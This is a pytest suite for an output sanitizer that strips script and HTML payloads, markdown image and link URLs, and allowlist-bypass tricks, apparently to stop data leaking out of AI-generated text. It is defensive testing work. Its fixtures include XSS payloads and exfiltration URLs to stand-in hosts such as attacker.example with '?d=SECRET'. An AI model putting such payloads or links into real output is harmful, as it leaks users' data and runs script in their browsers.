"""Output sanitization (threat model T-33, C-45)."""

import time

import pytest
from pydantic import ValidationError

from app.guards.policy import GuardPolicy
from app.guards.sanitize import (
    IMAGE_REMOVED,
    LINK_REMOVED,
    MAX_SANITIZE_CHARS,
    OutputSanitizer,
    is_allowed,
    sanitize_output,
)

IMG, LINK = ["img.example.com"], ["docs.python.org"]
EXFIL = "https://attacker.example/p.png?d=SECRET"


def clean(text: str) -> str:
    return sanitize_output(text, IMG, LINK).text


# -- HTML / script ---------------------------------------------------------------------
@pytest.mark.parametrize(
    "payload",
    [
        "<script>alert(1)</script>",
        "<SCRIPT SRC=//attacker.example/x.js></SCRIPT>",
        '<img src=x onerror="alert(1)">',
        "<svg/onload=alert(1)>",
        '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        '<a href="javascript:alert(1)">x</a>',
        "<!--><img src=x onerror=alert(1)>-->",
        "<details open ontoggle=alert(1)>",
    ],
)
def test_output_script_neutralized(payload: str) -> None:
    out = clean(f"Hello {payload} world")
    assert "<" not in out.replace("&lt;", "")
    assert "alert(1)</" not in out


def test_dangerous_element_content_removed_but_text_kept() -> None:
    res = sanitize_output("<b>Bold</b> text <script>steal()</script>end")
    assert res.text == "Bold text end"
    assert res.html_removed == 3


def test_unclosed_tag_is_escaped() -> None:
    assert clean("Here <img src=x onerror=alert(1)") == "Here &lt;img src=x onerror=alert(1)"


def test_comparisons_survive() -> None:
    assert clean("if x < 3 and y > 5") == "if x < 3 and y > 5"


def test_code_blocks_untouched() -> None:
    fenced = '```html\n<button onclick="save()">Save</button>\n```'
    assert clean(fenced) == fenced
    assert clean("Add a `<br>` tag") == "Add a `<br>` tag"
    indented = "Example:\n\n    <div></div>"
    assert clean(indented) == indented


# -- Markdown images -------------------------------------------------------------------
@pytest.mark.parametrize(
    "payload",
    [
        f"![chart]({EXFIL})",
        f'![a]({EXFIL} "title")',
        f"![a](<{EXFIL}>)",
        "![a](https&#58;//attacker.example/p.png)",  # entity-encoded colon
        "![a](//attacker.example/p.png)",  # protocol-relative
        "![a](https://img.example.com@attacker.example/p.png)",  # userinfo trick
        "![a](https://attacker.example\\@img.example.com/p.png)",  # backslash trick
        "![a](https://img.example.com.attacker.example/p.png)",  # look-alike suffix
        "![a](http://img.example.com/p.png)",  # images must be HTTPS
        "![a](data:image/svg+xml;base64,PHN2Zy8+)",
    ],
)
def test_markdown_image_url_stripped(payload: str) -> None:
    res = sanitize_output(f"Result: {payload}", IMG, LINK)
    assert IMAGE_REMOVED in res.text and "attacker" not in res.text and "data:" not in res.text
    assert res.images_removed == 1


@pytest.mark.parametrize("ref", ["![chart][r]", "![r][]", "![r]"])
def test_reference_style_images_stripped(ref: str) -> None:
    res = sanitize_output(f"{ref}\n\n[r]: {EXFIL}", IMG, LINK)
    assert "attacker" not in res.text and res.images_removed == 1


def test_allowlisted_image_kept_including_subdomain() -> None:
    for text in ("![d](https://img.example.com/a.png)", "![d](https://cdn.img.example.com/a.png)"):
        assert clean(text) == text


def test_no_allowlist_means_no_external_images() -> None:
    assert sanitize_output("![d](https://img.example.com/a.png)").text == IMAGE_REMOVED


# -- Links -----------------------------------------------------------------------------
def test_offlist_and_javascript_links_become_text() -> None:
    assert clean("[Reset password](https://attacker.example/x)") == f"Reset password {LINK_REMOVED}"
    assert clean("[click](javascript:alert(1))") == f"click {LINK_REMOVED}"
    assert clean("<https://attacker.example/?d=1>") == LINK_REMOVED
    assert clean("Upload to https://attacker.example/c?d=1.") == f"Upload to {LINK_REMOVED}."
    assert clean("go www.attacker.example/x now") == f"go {LINK_REMOVED} now"


def test_nested_image_inside_link() -> None:
    out = clean(f"[![a]({EXFIL})](https://attacker.example/c)")
    assert out == f"{IMAGE_REMOVED} {LINK_REMOVED}"


def test_allowlisted_links_kept() -> None:
    for text in (
        "See the [tutorial](https://docs.python.org/3/tutorial/).",
        "Docs: https://docs.python.org/3/library/re.html",
        "[g][1]\n\n[1]: https://docs.python.org/3/",
    ):
        assert clean(text) == text


def test_offlist_reference_definition_removed() -> None:
    res = sanitize_output("[docs][1]\n\n[1]: https://attacker.example/?d=S", IMG, LINK)
    assert "attacker" not in res.text and res.links_removed == 1


@pytest.mark.parametrize(
    "url,ok",
    [
        ("https://docs.python.org/x", True),
        ("https://sub.docs.python.org/x", True),
        ("https://DOCS.PYTHON.ORG./x", True),
        ("https://docs.python.org.evil.com/", False),
        ("https://evildocs.python.org.com/", False),
        ("https://docs.python.org@evil.com/", False),
        ("https://evil.com\\@docs.python.org/", False),
        ("https://%64ocs.python.org/", False),
        ("javascript://docs.python.org/%0aalert(1)", False),
        ("/relative/path", False),
        ("", False),
    ],
)
def test_host_matching(url: str, ok: bool) -> None:
    assert is_allowed(url, LINK) is ok


# -- Fail closed -----------------------------------------------------------------------
def test_structure_changing_trick_falls_back_to_plain_text() -> None:
    # Removing "<b>" turns line 1 into a code fence opener, which would close the real
    # fence early and expose the <script> as live HTML. The verifier must catch it.
    res = sanitize_output("``<b>`\n```\n<script>alert(1)</script>\n```")
    assert res.fallback and res.text.startswith("~~~") and res.text.endswith("~~~")
    assert OutputSanitizer().residual(res.text) == []


def test_fallback_fence_cannot_be_closed_from_inside() -> None:
    res = sanitize_output("~~~~~\n<img src=x onerror=alert(1)>\n" + "a" * (MAX_SANITIZE_CHARS + 1))
    assert res.fallback and res.text.startswith("~~~~~~text")


@pytest.mark.parametrize(
    "payload", ["<!--" * 4000, "<script>" * 2000, "![x](<" * 2500, "[" * 15000, "<a" * 8000]
)
def test_pathological_input_is_fast(payload: str) -> None:
    start = time.perf_counter()
    sanitize_output(payload)
    assert time.perf_counter() - start < 2.0


# -- Policy ----------------------------------------------------------------------------
def test_policy_domain_validation() -> None:
    p = GuardPolicy(image_domain_allowlist=["IMG.Example.com.", "img.example.com"])
    assert p.image_domain_allowlist == ["img.example.com"]
    for bad in ("https://x.com", "*.x.com", "x.com/path", "localhost", "x.com:443", "a@x.com"):
        with pytest.raises(ValidationError):
            GuardPolicy(link_domain_allowlist=[bad])
